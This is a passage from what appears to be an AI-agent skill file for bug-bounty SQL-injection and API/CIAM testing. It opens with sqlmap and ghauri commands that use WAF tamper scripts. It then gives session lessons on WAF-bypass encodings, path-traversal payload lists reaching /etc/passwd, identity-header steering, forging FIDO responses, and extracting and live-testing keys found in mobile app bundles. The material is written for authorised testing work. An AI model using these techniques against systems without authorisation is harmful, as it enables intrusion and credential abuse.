3. DBMS confirmed (version string or timing proof)
4. What data was extracted (use database()/version() only — no PII)
5. Screenshot or response diff showing vulnerability
6. CVSS score estimate:
   - SQLi with data extraction → CVSS 9.8 (Critical)
   - Blind SQLi → CVSS 8.8+ (High-Critical)
   - Auth bypass SQLi → CVSS 9.8 (Critical)
7. Remediation: parameterized queries, ORM usage, input validation
```

**Bug bounty report template**:
```
## Vulnerability: SQL Injection ([Type]) in [Endpoint]
**Severity**: Critical / High
**CVSS**: 9.8

### Summary
[One-line description]

### Steps to Reproduce
1. Navigate to [URL]
2. Intercept request with Burp Suite
3. Modify [parameter] to: [payload]
4. Observe [response / delay / DNS callback]

### Impact
An attacker can [extract all DB data / bypass auth / achieve RCE].

### Proof of Concept
[HTTP Request screenshot]
[Response showing database() = 'targetdb']

### Remediation
Use parameterized queries or prepared statements.
```

---

## TOOLCHAIN (Efficiency-ranked)

```
Phase          Tool                    Purpose
─────────────────────────────────────────────────────────
Recon          gau, waybackurls, katana  URL + param discovery
Surface        ParamSpider, JSluice    JS endpoint + param mining
Interception   Burp Suite              Manual testing, Repeater, Intruder
DBMS ID        Manual probes (curl)    Fingerprint before tooling
OOB/OAST       Burp Collaborator / interactsh  Blind/async detection
Automation     sqlmap, ghauri          Post-confirmation extraction
Android        jadx, adb, drozer       APK reverse + ContentProvider test
Reporting      Markdown template       Structured bounty report
```

**sqlmap smart usage** (post-manual confirmation only):
```bash
# Basic:
sqlmap -u "https://target.com/page?id=1" --batch --dbs

# With custom header injection:
sqlmap -u "https://target.com/" --headers="X-Forwarded-For: *" --level=5 --risk=3

# POST body:
sqlmap -u "https://target.com/login" --data="user=admin&pass=x" -p user

# Custom tamper for WAF:
sqlmap -u "URL" --tamper=space2comment,between,randomcase --batch

# Second-order:
sqlmap -u "https://target.com/profile" --second-url="https://target.com/admin/users"

# Ghauri (faster, WAF-bypass native):
ghauri -u "https://target.com/page?id=1" --dbs --level=3
```

---

## QUICK REFERENCE — DBMS CHEATSHEET

| Feature | MySQL | MSSQL | PostgreSQL | Oracle | SQLite |
|---------|-------|-------|------------|--------|--------|
| Version | `@@version` | `@@version` | `version()` | `banner FROM v$version` | `sqlite_version()` |
| DB name | `database()` | `db_name()` | `current_database()` | `ora_database_name` | `(SELECT name FROM pragma_database_list)` |
| Tables | `information_schema.tables` | `sysobjects` | `information_schema.tables` | `all_tables` | `sqlite_master` |
| Comment | `--` `#` `/**/` | `--` | `--` | `--` | `--` |
| Sleep | `SLEEP(N)` | `WAITFOR DELAY '0:0:N'` | `pg_sleep(N)` | `DBMS_PIPE.RECEIVE_MESSAGE` | heavy query |
| Concat | `concat(a,b)` / `a||b` | `a+b` | `a||b` | `a||b` | `a||b` |
| Stacked | `;` (if allowed) | `;` | `;` | limited | `;` |

---

## MINDSET: TOP 1% HUNTER RULES

1. **Test EVERY parameter** — headers, cookies, JSON keys, XML nodes, path segments. Scanners miss headers 90% of the time.
2. **Fingerprint before firing** — 3 probes to confirm injection type saves 50 payloads.
3. **OAST first for blind** — time-based has false negatives on async code. OAST catches what time-based misses ($20k lesson).
4. **Second-order is underexplored** — most hunters skip it. Registration/profile fields that feed admin queries are gold.
5. **WAF is not a stop sign** — it's an obstacle. Try 5 bypass techniques before concluding not vulnerable.
6. **False positive kills credibility** — confirm with consistent time delay AND boolean AND data extraction.
7. **Chain the bug** — a blind SQLi that extracts admin creds + auth bypass = Critical, not just High.
8. **Android and API are blue ocean** — ContentProviders and GraphQL endpoints are massively undertested.
9. **Work smart** — 5 manual probes on the right endpoint beats 10,000 automated payloads on the wrong one.
10. **Document as you go** — screenshot every step; Burp export the winning request immediately.


<!-- 2026-11 cross-cutting lessons (appended by a mobile-CIAM programme session) -->

---

## Cross-cutting lessons — 2026-11 (CIAM / gateway auth-surface session)

**An empty-body `403` from an API gateway is an input-filter rejection, not an authentication verdict.** Gateways
run input filters that reject malformed header values (a non-numeric id, the literal string `None` from a failed
variable interpolation, a missing version header) with `403 Access Denied` and an empty body. That is a *filter*
rejection, not the origin's auth result. **Re-run the identical request on a brand-new cookie jar with a brand-new
throwaway account before drawing any conclusion from a 403.** A header you blamed for the 403 may be irrelevant —
the same request succeeded with it, without it, and with two different values of it.

**Never reuse one cookie jar across probes.** A shared `requests.Session` carries the previous principal's session
cookie, so the same request can flip between `200` / `401` / `403` depending only on what ran before it. One fresh
jar per probe. Attach a session deliberately, and only for the control probe that is *meant* to have one.

**Where the identity travels is a separate axis from what the identity is.** A server may read the subject id from a
raw HTTP header while the shipped client sends the same value as a query parameter (or the reverse). Test the value
in every plausible carrier — header, query, body, path — before concluding an endpoint is closed. Copying the
client's request shape is not the same as reproducing what the server actually reads; on one real CIAM the client's
query-parameter form returned `401` while moving the identical value into a header returned `200` with the
victim's id bound into the response.

**One-shot server state creates false negatives.** If the resource is one-shot per identity, your own earlier probe
consumed the slot and the next identical request now fails. Re-verify every "blocked" result against a fresh,
reporter-created account.

**Prove the state change, not the `200`.** Show the victim's own identical request being refused afterwards
(`ALREADY_EXISTS` / `ERR_*_ALREADY_*`); that is what turns "I got a 200" into "I wrote state owned by another
principal", which is a real integrity impact and survives triage.

**Never let a blocked final step inflate the severity.** If the obvious next step of a chain (a vendor attestation,
a signature, an approval) cannot be completed from your network, say **"this step was not completed and is not
claimed"**, describe exactly what blocked it, and score the severity on what you actually proved. An overclaimed
chain gets the whole report closed — including the parts you genuinely did prove.

**For this skill specifically:** a `403` with an empty body on a SQL parameter is the classic gateway
filter false-negative. Re-run on a fresh jar before concluding the parameter is filtered.

## General lessons (2026-11-04 - CIAM stateless-identity session)

General, target-agnostic rules distilled from a deep mobile-CIAM hunt. They apply to any programme; the identifiers in the lessons are placeholders.

### L-PRECOND - A 401 on a branch is usually a missing state precondition, not an authorization verdict

Before concluding "the server rejected the mismatched id", prove the precondition: call the
endpoint that **creates** the state (the onboarding / registration call) with the same flow or
journey header the real client uses, and confirm a challenge is actually issued. Two ways to
fool yourself:

- the staging call **silently downgrades** instead of erroring - without the flow header it returns
  a *menu* (`200`) rather than a challenge, so no state exists and every later call `401`s. You
  will read that as "the server compared the ids and rejected the mismatch";
- the server performs **no comparison at all**, and the `401` was about *state*, not identity.

Rule: rebuild the client's exact call shape from the client code - every header, in order - before
drawing any conclusion from a negative result. One missing header produces a false negative that
looks exactly like a working security control.

### L-GW - Read the `source` on a gateway 403; it names the layer that produced the verdict

A body like `{"errors":[{"code":"403","detail":"Access Denied","source":"apigw"}]}` came from the
**API gateway**, as a deterministic input filter on the request shape - not from the origin's
authorization logic, and not from a rate limiter. The gateway naming its own layer tells you which
conclusion is safe to draw. Always re-run the identical request with the offending header removed:
if it then succeeds, the filter protects nothing, and you have *proven* that rather than assumed it.

Corollary: an origin-level `401`/`403` with no `source` field is the one that carries an auth
verdict. The two must never be read the same way.

### L-EVID - Keep the evidence in the project, not in a temp transcript

Raw output written to a task's temporary output file can vanish mid-session, leaving you citing a
file that no longer exists. Redirect every long-running probe's output straight into a project
log (`> name.log`), and keep a checker that asserts **every path cited in the report exists**
before you send it. A report citing a missing file gets closed as unreproducible, and the
reproduction steps go with it.

---

## Session lessons (appended 2026-11-05 — WAF-blocked injection sweep)

### L-WAF403 — A WAF 403 on your payload is NOT a verdict, in either direction

This is the single most common false conclusion in injection testing. A web application firewall
that rejects SQL-shaped or script-shaped input returns a **403 block page** that often *mentions*
the thing it blocked ("a SQL command", "malformed data"). That page is a **filter rejection**,
and it tells you nothing about whether the payload is dangerous behind the filter.

- **It does not prove safety.** The WAF may be missing an encoding, a case variant, a unicode
  escape, a comment syntax, or a parameter the rule does not cover.
- **It does not prove vulnerability.** There is no injection here — a firewall blocked it.
- **The block page is not evidence for the report.** Quoting a WAF block page in a report reads
  to a triager as "the tester saw an error page and wrote it up". Never quote one.

What to do instead:

1. **Re-test through the transforms the WAF usually misses**: double URL-encoding, unicode /
   overlong encodings, mixed case, inline comments, alternative whitespace, and the same payload
   split across two parameters.
2. **Compare against a baseline** for the same endpoint. A response that is identical in status,
   length and body to the control request is a *filter* verdict. A response that differs in
   body, errors differently, or takes a different amount of time is a *lead* worth digging into.
3. **Assert on the response body, never on the status code.** A `500` is a lead, not a finding —
   open it and look for a query fragment, a stack trace, or a changed row count. A `200` is a
   lead too — a `200` with an empty list is not a data read.

### L-WAFREF — Record the reflection context, not just that a value is reflected

If a parameter's value comes back in the page, the length of the response changes with the
payload. That is a cheap way to find live reflection points, and it also separates routes:

- **reflected** (length varies with the payload) — the value reaches the response;
- **not reflected** (length constant for every value) — the value is consumed server-side and
  never rendered, e.g. it is used to look up state and the result is a fixed page.

Knowing which is which prevents two silly outcomes: chasing a reflection that is not there, and
reporting a reflection that is only in a `canonical`/`og:url` meta tag, which is escaped and
therefore not a bug.

### L-WAFSIG — Compare response signatures, not response bodies, at scale

For a sweep of dozens of payloads across a dozen endpoints, the efficient unit of comparison is
a **signature** — `(status, content-type, length)` — plus a marker scan for error/injection
keywords. Print only the rows whose signature differs from that endpoint's baseline. This keeps
a large sweep readable, and it makes the "everything came back identical to the control" result
obvious, which is itself a finding worth recording as a clean negative.

---

## General lessons (2026-11-05 - vendor-RP-gated CIAM escalation session)

### L-ONESHOT - A second attempt failing does not mean the first one succeeded

When a flow is one-shot per principal (a registration slot, a nonce, a challenge, a
verification code), the *second* call legitimately fails with an "already used / already
registered / expired" style error - **even when the first call did nothing at all**. Reading
that second error as proof that the first call succeeded is the single easiest way to report
a takeover that never happened.

Before claiming a state change from a second-call error:
- re-read the first call's response and confirm it actually reported success;
- confirm the state changed for a **principal you own** and that you can observe the change
  from a **fresh** session, a fresh cookie jar, and a fresh token;
- prove the same error does NOT appear after a deliberately failed first attempt (this is the
  control that separates "it worked" from "the slot is simply consumed by the attempt").

If the control fails, the second-call error proves only that the slot was spent, nothing more.

### L-SHAPE - "The same error for every id" is usually a broken request shape

A differential that returns one identical error for your own id, another tenant's id and a
non-existent id is very often **not** a negative result - it is a request that never parsed.
GraphQL input types with several non-null fields, REST endpoints with a required path
segment, and SDK payloads with a required envelope all produce exactly this signature.

Before reading a differential, resolve the **exact** input shape from the client itself
(Apollo/GraphQL generated model classes, Retrofit method signatures, OpenAPI schemas) and
replay with every required field present. Then re-run the three-way differential. Only a
differential taken with a shape the real client uses is evidence.

The same discipline applies in reverse: a finding that was parked on a bad shape should be
re-tested before it is closed.

### L-COOKIE - The session cookie is part of the credential

When a login is split across several HTTP calls (enrolment -> authorize -> token, or a
multi-leg SSO), each leg usually needs the **cookie set by the previous leg**. A probe that
builds a fresh HTTP client per request silently loses that cookie and fails in ways that look
like server-side policy: an OAuth code exchange that answers "missing parameter, code", a
journey that answers "login failure", a step that answers "invalid session".

Keep **one** cookie jar for the whole flow, log the `Set-Cookie` of every leg, and treat a
"missing parameter / login failure" on a later leg as a **client bug first**.

### L-RETRACTION - Withdraw an escalation with evidence, do not quietly keep the claim

When a report says "this chain would become <higher impact> if step N completed", push step N
to its end and then **say what happened**. If it fails, the report must carry the failure and
its reason, and the higher-impact claim must be withdrawn explicitly.

A report that documents its own failed escalation is markedly stronger than one that leaves
the claim open: it shows the finding was taken to its boundary, and it stops the triager from
spending the budget rediscovering the same wall. Rewrite the "outstanding step" paragraph
rather than appending a footnote, and correct any **stated reason** that turned out to be
wrong - a wrong reason is more damaging than a missing one.

### L-UAF - A UAF/FIDO final challenge is a structured object, not the raw challenge

When synthesising a FIDO/UAF registration or authentication response, the "final challenge"
(`fcParams`) that the server hashes is usually **not** the challenge string the server issued.
In the common implementation it is a serialised object - base64url of a small JSON document
carrying the app id, the challenge, a channel-binding object and a facet id - and the
`FINAL_CHALLENGE_HASH` in the key-registration data is the hash of **that encoded string**.
Send the raw challenge and the hash silently mismatches.

Watch the failure signature: a wrong final challenge is usually rejected **at parse time**,
with the same error as a garbage payload. If your "well-formed but rejected" payload returns
exactly the same error as an empty string, the payload is not reaching the validator - the
envelope is wrong, not the signature.

Also derive the facet/app id the way the client does. When the registration request carries
no app id, mobile SDKs commonly fall back to a **signing-certificate hash**
(`android:apk-key-hash:` + base64(SHA1(signing cert))), which means a synthetic response
must reproduce the app's real signing certificate or it will never validate. That hash is
recoverable from the app package (its signing certificate) - if you pruned the package,
keep the certificate fingerprint next time.

### L-VENDOR - When a vendor service validates the payload, the bank is relaying a verdict

In mobile-CIAM and identity programmes the attestation is frequently validated by a **vendor
Relying Party** that the bank's own authentication server calls server-side and whose verdict
it relays back. Two consequences for reporting:

- The bank's endpoint rejecting your payload may be the **vendor's** rejection, not a defect
  in the bank's code. Read the server's *code* carefully: a different error code for a
  well-formed payload than for a malformed one usually means "parsed, then rejected upstream".
- The vendor host is **third-party** and out of scope. Observe its verdict only through the
  in-scope endpoint; never send crafted payloads to the vendor service itself.

When this is the case the honest finding is "the missing authorization is real, the escalation
terminates at a vendor control", and the impact section must say exactly that.

### L-STEER - Sweep identity steering across every entry point of the identity provider

A missing authorization on one authentication journey does not mean the rest of the identity
provider is loose - and the inverse is also true. A client-supplied identity header that one
journey honours is worth testing everywhere the same identity can be supplied:

- the **token endpoint / authorization endpoint**: `login_hint`, `username`, `id_token_hint`,
  `prompt`, `acr_values`, a wider `scope`, a different `response_type`, dropping PKCE, and
  dropping the anti-CSRF parameter;
- the **authentication endpoint's index selectors**: `authIndexType` = `service`, `user`,
  `resource`, `policy`, `scripted`, and the bare endpoint with no index at all;
- the **session-establishment endpoint**: does the enrolment/registration leg honour the same
  identity header as the challenge leg?
- the **resource API**: does the API gateway honour the header the way the identity server
  does, or only the identity server?

Two checks make the result meaningful: decode the issued token and confirm the **subject and
the customer/resource id claim** (a "successful" login can still issue an anonymous or
unbound principal), and confirm the target used in the test is one you created.

A negative sweep is worth writing down: "no identity-steering vector exists on the identity
provider" is a real result that stops the next session from repeating it.

---

## TARGET-AGNOSTIC LEARNINGS - 2026-11-05 (triPica / multi-tenant SaaS API)

Verified this session. Generalise; drop the target names.

### L1. A User-Agent check is not an access control (and it is usually two layers)
Multi-tenant SaaS demo/prod APIs (React-Native + Java/Spring "use-case tier" stack) frequently
restrict their mobile app's API with **nothing but a `User-Agent` string test**.
* Browser-like UA -> app-layer `403` with a **constant** `errorId` (the same id is reused as the
  generic "access denied" id, so it tells you nothing).
* The mobile app's own UA (e.g. `okhttp/4.9.3`) -> **everything is served normally**.
* **Empty** UA -> a *different*, lower-layer (nginx) 403 with an **HTML** body.
Tell the layers apart by body shape: JSON `{"trpcStatus":403,...}` = app layer;
`<html><title>403 Forbidden` = edge/proxy layer.
**Always try the mobile UA first on any "browser-only" API.** Then the whole surface opens.
Also record the *constant* errorId: if the same id appears on unrelated 403s, it is a generic
denial, not a per-resource error.

### L2. The anonymous token often arrives in the RESPONSE header, and write ops need it
The anonymous/prospect JWT is echoed in the **`Authorization` response header** of a public GET,
not in the body. It is easy to dismiss as a trap ("the token is in a header so it is fake").
Check it: it is a **real signed token**, and write operations (e.g. creating an order) return
`400` without it and `201` with it. Treat it as a *prospect* token - legitimate for creating
prospect-scoped records, not a session.

### L3. Validation runs BEFORE authorization - use the status code as a shape oracle
Consistent ordering across the whole tier:
* `400` = your body is wrong (reached the validator).
* `403` = body was right, you are not allowed.
* `412` **with a semantic `errorCode`** (e.g. `MISSING_<THING>_OUID`) = **the business layer ran
  with no credential at all**. This is the strongest unauthenticated-reachability signal you can get.
So bisect a `412` by satisfying the named precondition and watch it turn into `403`: that proves
the business logic executed before the auth check. A `403` that flips to `400` when you fix the
body means validation is *before* auth on that route.

### L4. A 404 on one tenant's OpenAPI list means a REDUCED DEPLOYMENT, not a missing feature
The same product runs several tenants with different module sets. Enumerate **at least two
tenants** before concluding an endpoint does not exist. A tenant with a short path list usually
is missing the whole use-case/agent tier - which changes where the interesting bugs live.
Compare path counts across tenants: a tenant with 31 vs 86 vs 89 paths tells you which one has
the customer/agent operations deployed.

### L5. Use-case-tier registration usually cannot be completed - use the order tier instead
Pattern: a "registration" endpoint that **creates a new Sandbox/order on every POST** can never
validate an emailed PIN, because the PIN is bound to the *first* order and each retry makes a
new one (error code stays `BAD_ORDER_VALIDATION_CODE` forever, with the correct code, the
correct uuid, and every token variant).
The working path is the lower-level order API:
1. public GET -> take the **response-header** token;
2. POST the order with `characteristics` containing the validation field **present but empty**
   (if the key is missing you get `MISSING_ORDER_CHARACTERISTICS` and **no PIN mail at all**);
3. read the 4-digit PIN from the mailbox;
4. **PUT the same order back** with the field filled in;
5. `POST .../login/jwt` -> real session.
Build the order from **that tenant's own** catalogue, not from another tenant's.
This is what unlocks every authenticated test (IDOR/BOLA/BAC) in a self-service SaaS.

### L6. Prove a parameter is *used* before you call it an IDOR
Two traps that produce false positives:
* A response that differs between two inputs can be **LLM non-determinism**, not data switching.
  Re-request with a **random/garbage identifier** and compare. If random == your own value,
  the parameter is ignored -> no IDOR.
* Some endpoints accept an id but **ignore it and return the caller's own object**. Diff the
  caller's own id against a *random* id; identical bytes -> the endpoint ignores the parameter.
Always run both controls (own id, random id) before writing an IDOR claim, and say so in the
report. Negative controls that clear the bug are what keep a report alive.

### L7. "Unauthenticated row factory" endpoints: real but bounded
Password-reset style endpoints sometimes need no credential, **create a Login + Customer row for
any supplied address**, and echo the whole internal object (including `password`,
`oldPassword1/2`, `passwordToken`, `refreshTokens`, `customerOuid`).
Prove the bound with these negative controls before reporting:
* does it ever return a **populated** `passwordToken`? (empty -> no takeover)
* does it ever touch the **existing** account row, or always mint a new one? (new -> no takeover)
* can a victim still register / log in with an address the attacker pre-created? (yes -> no squat)
* is the response identical for existing vs non-existing addresses? (yes -> **no existence oracle**)
Report it as unauthenticated record creation + schema disclosure, at the score that matches -
not as account takeover.

### L8. Measure the throttle instead of asserting it
"To establish that no rate limiting is enforced, N consecutive unauthenticated calls were issued
from a single client; all N returned 2xx and produced N distinct persisted records in X seconds."
Quote the count and the elapsed time. It converts an assertion into a measurement.

### L9. Filter parameters that are silently ignored are a dead end
Before probing an injectable filter/`query` parameter, **prove the filter changes the result set**
(ask for `end:1` and count the rows). Many APIs accept a rich `filters=` JSON blob and ignore it
entirely. If the row count never changes, there is no query builder to attack -> stop.
A keyword WAF in front of the app (blocks `OR`/`UNION`/`SELECT`/`/*` in the raw query string and
returns an HTML 403) is *not* evidence of an injection behind it - and finding a bypass of the
WAF is only worth it if the value reaches a sink.

### L10. Path traversal: let the proxy answer
`..%2f` chains usually get **400 Bad Request** at the edge (normalised) and `..%252f` gets 403 -
that is the proxy closing the door, not the app. Only a body that actually contains a foreign
file's content is a finding. Check the *body*, not the status.

### L11. Read the mobile app's JS bundle as the endpoint inventory
The APK's React-Native bundle (`assets/index.android.bundle`) is a Hermes string blob: read it
**directly** (never grep-only) and extract the hostnames, API paths, third-party endpoints and
embedded keys. It named every host and several paths I had not guessed. It also distinguishes
which hardcoded keys are **in scope** (present in the in-scope APK) from keys found in an
out-of-scope sibling web app - check the in-scope artifact before filing a key finding.
Also mine the bundle for the app's own **service credentials** (e.g. an APIM `apikey` header) and
confirm them live with a plain `curl`.

### L12. Temp-mail pragmatics
`mail.tm`: the address must be **lowercase** or `POST /api/token` 401s (the service normalises);
`POST /api/accounts` can 422 "already used"; the message body may be **HTML-only** and `html` is
a JSON **array**, not a string - normalise it or you will "find no PIN" in a mail that has one.
Localised templates break fixed regexes ("is your 4 digit PIN" vs "c'est votre code PIN") -
use a loose standalone 4-digit fallback.

---

## Session lessons (appended 2026-11-05 — a sweep that tripped an edge rate-limit)

### L-RATELIMIT — A burst of parallel agents will get your IP banned, and the ban fills your evidence with 403s

Running several agents against the same host at once tripped a temporary Cloudflare ban on the
web tier. What it looked like, and how to recognise it:

- **Every** request to that host starts answering `403` with a **4-byte body** (`Forbidden`) —
  *not* a Cloudflare challenge page, and the response still carries the **origin's own headers**
  (Heroku/router `via:`, `x-request-id:`, `cf-cache-status: BYPASS`). A real application 403
  looks nothing like this.
- **Other hosts on the same vendor keep answering 200.** That asymmetry is the tell: an
  application-level block would not selectively affect one hostname.
- **The ban is temporary and needs no action** — it expired after roughly 5-8 minutes of quiet
  traffic and every path returned 200 again, including the ones that had been 403.

Consequences, and the rules that follow:

1. **A 403 in your evidence is not a result.** Never report "the endpoint blocked the payload",
   never treat it as a closed door, and never let it stand as evidence of anything. Every
   conclusion resting on a 403 must be re-tested after the pause.
2. **Detect the ban before you act on it.** Re-probe a **known-good path** (one that reliably
   returns a specific body). If that path also 403s, you are rate-limited: stop all traffic to
   that host, sleep ~3 minutes, then re-probe. If it returns 200 again, the original 403 was
   real.
3. **Budget the host globally, not per agent.** If several agents share a host, the host's
   request budget is shared too. Give each agent a **1-request-per-6-seconds** allowance, and
   run the agents in **sequential batches** rather than all at once.
4. **Re-verify the earlier sweep.** The 403s in the evidence files collected during the ban
   window have to be labelled as rate-limit artefacts and the affected probes re-run — otherwise
   a false negative ("the endpoint is blocked") silently replaces a true result.
5. **Keep per-host evidence separate.** The hosts that were *not* banned (the API tier in this
   case) produced valid results throughout and did not need re-testing. Know which is which
   before discarding work.

### L-WAFCTRL — Always send the same payload WITHOUT the token the WAF blocks

A Cloudflare WAF that blocks a payload gives you no information about what the origin would do.
The control that recovers it: **re-send the same request with only the offending token removed**
and see how far it gets.

In this session, an XML body containing `<!DOCTYPE` was answered `403` by the WAF on every
`ably.com` route. Re-sending a **plain** XML body with no DOCTYPE returned the origin's own
validation error (`422 reCAPTCHA verification failed`) — proving the app does not parse those
bodies as XML and that the WAF, not the app, was the only thing in the way.

Without that control you cannot distinguish three very different situations:

- the app parsed it and was **vulnerable**;
- the app parsed it and **rejected it safely**;
- the **WAF** stopped it and the app's behaviour is **unknown**.

The same trick works for SQL-ish payloads: send the payload with the comment, the quote and the
keyword removed, and see whether the origin's error changes shape.

---

## General lessons (2026-11-05 - evening session: CIAM journey boundaries, operation-set replay, closing a SQLi ladder)

### L-STATEGATE - a request flag can switch a branch between "fresh" and "continue"

Some branches are gated on **state**, not on identity. A request flag (a "forgot",
"resume", "continue", "existing" header/parameter) selects the path that requires the
principal to *already* hold a pending record; the same request **without** the flag starts
a fresh flow for any principal. The consequence for testing is that a matrix run against
one principal is self-invalidating: row N changes the precondition for row N+1, and a
later row that "fails" may only be failing because it inherited a precondition.

Rules:
* one **fresh synthetic principal per matrix row**, always;
* a 401 "login failure" on a branch that demonstrably honours an identity header means
  **"state precondition not met"**, not "identity check failed" - test the same row
  without the flag before drawing any conclusion;
* when the state gate is discovered, **re-run the headline PoC without the flag**: the
  cleanest reproduction is the one with no prior-state dependency at all;
* capture the **boundary matrix** (flag x header x value-exists) in the report, not just
  the success case - the boundary is what the vendor re-tests.

### L-CODEBOOK - the client ships the server's error-code table

Mobile and SPA clients usually ship an enum that maps backend error codes to the
server-side component names (`ERR_IAM_1xx_00x` -> `CustomerAlreadyRegistered`,
`ERR_IAM_1xx_00y` -> an "update the registration challenge" component name). Reading that enum from the
decompiled app is free, and it converts a pile of opaque codes into a map. Two uses:
* each code you can now name tells you **which server component produced it** - a
  challenge-fetch code, an update code and a customer-state code are three different
  layers, and they tell you how far your request travelled;
* a code that is **absent from the client enum** is a code the legitimate client never
  produces - your request shape is anomalous, and that absence is itself evidence.

Server-side exception messages leaking through the same field (a null dereference naming
the API the framework called) are a **mechanism oracle**: they tell you which framework
call your input reached. Cite them as root-cause evidence, not as a separate finding -
stack-trace disclosure is usually excluded by most programmes.

### L-NOCRASH - a matrix variant that crashed produced no verdict

In a payload / shape matrix, a variant that died client-side (a missing constant, a bad
import, an exception in the builder) **has no result**. It must be recorded as *not
executed*, never as "the same as the others". Those crashed rows are frequently the
interesting ones - the shapes that carry the certificate chain, the second attestation
type, the alternate algorithm. Re-run every crashed variant after the fix, on a fresh
principal, and only then summarise the matrix.

### L-IDENTITYHDR - in a CIAM journey the subject is often a request header

In ForgeRock/Keycloak-style CIAM journeys the caller's identity is frequently **not in
the body at all**. Read the client's HTTP interface: the subject may be a per-request
**header** (`username`, `customer-id`, `idToken`, `transaction-id`) rather than a JSON
field, and the *branch* may be selected by another header. If a request that names a
principal returns an artefact **bound to that principal** (an id, a challenge, a
certificate request, a token), the branch is missing authorization - no further proof is
needed.

Always run the **transport differential** as well: send the same value as a header, then
as a query parameter, then in the body. A negative in one position and a positive in
another proves which input the server actually honours, and it is a cheap, hard-to-refute
piece of evidence.

### L-INERT - "the second identity field is inert" needs both halves proven

When a request carries two identity-ish fields and only one is honoured, the claim
"the other is inert" has two halves and both must be shown:
* the **honoured** field demonstrably binds the result (the artefact names it); and
* the **ignored** field has no effect across all of {same value, a different principal, a
  third principal, garbage, absent, in the wrong position, both at once}.

Then separate the two questions people conflate: is the ignored field **ignored**, or is
it **validated but not compared**? A field that must *exist* but is never *compared* is a
different (and stronger) statement than a field that is not read at all. Report the
distinction - it tells the vendor exactly which check to add.

### L-OPSREPLAY - replay the client's own operation set to enumerate an API

When an API's shape is only known from the client (a mobile app, a thick client, an
internal dashboard), the most complete surface map you can get is **the client's own
operation set**. Extract every operation document (GraphQL/Apollo documents, REST specs,
protobuf definitions) from the shipped artefact and replay each one against the target
with no credentials. This is the complete survey of what the backend can answer, it needs
no guessing, and it produces a per-operation authorisation verdict that reads like a
coverage table in the report.

Practical notes: replay only read operations (never a mutation); supply type-aware
dummy values for required variables and record which operations failed on the variable
rather than on the authorisation; and cap any returned record to one, with personal
fields redacted to a type marker. The result is normally a clean split - public content
returns data, every customer-scoped operation refuses - which is exactly the negative
result the next session needs.

### L-SQLILADDER - close a SQLi hypothesis with a ladder, not a payload

Before closing (or claiming) SQL injection through a filter parameter, run a **ladder**
of payload families against it and record each family:

1. the bare value, the value with one quote, and the value with a quote plus comment;
2. a quote-only breakout attempt, and a double-quote breakout (second-order / nested
   document injection);
3. boolean and time-based shapes;
4. comment-splitting, conditional comments, pipe-concat, case mangling, extra
   parentheses, backslash escapes;
5. control-character separators (NUL, tab, newline, vertical tab);
6. non-ASCII look-alikes (fullwidth quote, unicode escape, double encoding).

A filter that answers **literally** (the same count for `x'`, `0` for `x'y`) is
sanitising the value, not evaluating it - that is a clean negative. Also test the
**one-character** value: many backends short-circuit a single-character filter and
return the whole collection, which is a curiosity, and occasionally a filter that
unlocks a collection that is otherwise restricted - check every collection against
both the unfiltered and the filtered shape before concluding.

Log which payloads the WAF blocks and which it lets through: a WAF that 403s multi-token
SQL patterns but passes a single keyword tells you what the filter parser sees, and it
is worth one line in the report.


---

# TARGET-AGNOSTIC LEARNINGS - 2026-11-05 (part 2)
General hunting lessons from a full API-surface session. Nothing here is
target-specific; apply them to the next target.

### L13 - A 412/400 with a semantic error code is usually NOT an auth bypass - it is validation ordered before authorization

The most common false positive in business-logic hunting: an unauthenticated request that
answers `412 Precondition Failed` with a semantic error code such as
`MISSING_<FIELD>`, `MISSING_<RESOURCE>_OUID` or `MISSING_<PLAN>_PRODUCT`.

That only proves the **validation** layer ran. It says nothing about the **authorization**
layer, because the request never reached it.

**Always re-test with the missing field populated.** If the response flips from 412 to 403,
authorization is enforced and the endpoint is protected - the lead is dead. If it flips to
2xx or to a *new* error code that implies a lookup, you have a real finding.

Treat 412-with-errorCode as a **lead to re-test**, never as a finding. Also re-test with a
valid low-privilege token: if anon and customer get identical statuses, there is no
privilege gap at all.

### L14 - Validate the authorization ORDER, not just the status code

The sequence of status codes as you enrich a request is itself a diagnostic. Run the route
with an empty body, then with the required field, then with a valid low-privilege token, and
compare:

| Anon + empty | Anon + field | Low-priv token + field | Reading |
|---|---|---|---|
| 400 | 400 | 400 | body validation only, nothing else reached |
| 412 | **403** | 403 | validation first, **authorization enforced** - protected |
| 412 | 412 | 412 | validation still failing - refine the body |
| 412 | **2xx / new lookup error** | ... | **business layer executed without a credential** - real lead |

The same table decides the severity of a *write* endpoint: a financial, provisioning or
administrative operation that returns 400/412 rather than 401/403 for an anonymous caller is
a candidate missing-authorization finding, but only the enriched test proves it.

### L15 - A path segment is not LFI by default - prove the segment is resolved to a filesystem path first

Before trying traversal payloads, establish whether the segment can reach the filesystem at all.
A locale code, a message-bundle key, an enum name, an opaque uuid and a database key do not
become file inclusion just because they sit in a URL path.

If it plausibly can (a locale/bundle/template/attachment/download segment), run a **payload
matrix** of at least 16 families in one pass and read the outcomes:
`../`, `%2e%2e%2f`, `..%2f`, `..;/`, `..%3b/`, double-encoding (`%252e%252e%252f`), `....//`,
backslash chains, `%c0%af` / `%c0%ae`, overlong UTF-8 slash, full-width dot, unicode slash,
null byte, absolute path (`/etc/passwd`), and a sibling framework file (`WEB-INF/web.xml`,
`application.properties`).

Interpret by layer: an edge/WAF **403 HTML** body means the request never reached the app
(lead closed for now); a **400** with a framework error page means it reached the app and the
parser rejected it (also closed, but note the app-level response); a **200/500 with file-like
content** is the finding. A `400` whitelabel page is *not* a stack-trace disclosure unless the
body actually contains one - check, do not assume.

---

## General lessons (2026-11-06 - CIAM branch scope, realm enumeration, app-id boundaries)

### L-BRANCHSCOPE - walk EVERY branch of an auth tree before calling a finding "the auth flaw"

An authentication service is a **tree**, and the client picks a branch with a
header or a menu answer. A finding that is real on one branch says nothing
about the other branches, and a report that only exercises the branch the
client uses invites the vendor to reply "the other journeys are properly
gated" - which, if true, is the single most useful sentence in their reply
because it narrows the fix to one node.

Always walk the whole tree, and drive each branch in **the exact shape the
client uses**, with three arms:
* the client's own header set + a real principal;
* the same, with **no** principal at all;
* the same, with a **non-existent** principal id.

The third arm is what separates "this branch is properly gated" from "this
branch's 401 was about something else" (a missing state precondition, a
gateway filter). When a branch answers 200 but names no principal, record it
as a **breadth** observation - the tree is open - and say plainly that it
issues nothing, because over-claiming a branch that hands out no credential
is the fastest way to lose a triager.

The **result is a scope statement**, and it is worth more than another
instance of the same bug: "this defect is unique to branch X; branches Y and Z
all refuse" tells the vendor exactly which node to fix, and it tells the
